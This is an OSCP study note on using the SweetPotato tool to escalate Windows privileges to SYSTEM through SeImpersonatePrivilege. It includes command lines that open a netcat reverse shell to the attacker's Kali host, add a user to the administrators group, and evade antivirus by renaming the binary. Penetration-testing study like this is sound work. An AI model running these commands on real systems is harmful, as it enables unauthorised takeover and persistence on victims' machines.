---
tags: [oscp, privesc, windows, potato, sweetpotato]
aliases: [SweetPotato]
---

# :LiCandy: SweetPotato

Back to [[00 - Which Potato to Use]]

> [!note] A "greatest hits" combo tool
> SweetPotato bundles several SYSTEM-token techniques (PrintSpoofer, RottenPotato, EfsRpc, and others) behind one binary. Handy when you want to try multiple mechanisms quickly, especially from a Cobalt Strike/compiled context.

## When to use
- `SeImpersonatePrivilege` Enabled.
- You want a single tool that can try different exploit backends.
- **Windows 8–10 / Server 2012–2019.**

## :LiDownload: What to download
- `SweetPotato.exe` (C# compiled). Some forks ship as `.exe`, some you compile from the C# source.

## :LiListOrdered: Step-by-step
```cmd
:: basic — run a command as SYSTEM
SweetPotato.exe -p C:\Windows\Temp\nc.exe -a "<KALI> 443 -e cmd.exe"

:: choose the exploit backend explicitly (varies by fork; check -h)
SweetPotato.exe -e PrintSpoofer -p cmd.exe -a "/c whoami"

SweetPotato.exe -e EfsRpc -p cmd.exe -a "/c net localgroup administrators user /add"
```
> [!note] Flags differ between forks (CCob original vs others). Always run `SweetPotato.exe -h` first to see the exact `-e` backends and parameter names.

## :LiTriangleAlert: Common errors & fixes

> [!bug] Unknown flags / different syntax
> Forks diverge. Run `-h`. If the fork's flags don't match any guide, switch to the dedicated tool for that backend ([[PrintSpoofer]] or [[RottenPotato and EfsPotato|EfsPotato]]).

> [!bug] One backend fails
> Try another `-e` backend. The whole point of SweetPotato is swapping mechanisms without changing tools.

> [!bug] .NET / AV issues
> Same as [[GodPotato]] — match .NET, drop to `C:\Windows\Temp\`, rename if AV flags it.

## :LiRefreshCw: Fallbacks
Prefer the single-purpose tools on the exam for predictability: [[PrintSpoofer]] → [[GodPotato]] → [[RottenPotato and EfsPotato|EfsPotato]].

## :LiLibrary: References
- SweetPotato (CCob): `https://github.com/CCob/SweetPotato`
- Alternate fork (uknowsec): `https://github.com/uknowsec/SweetPotato`
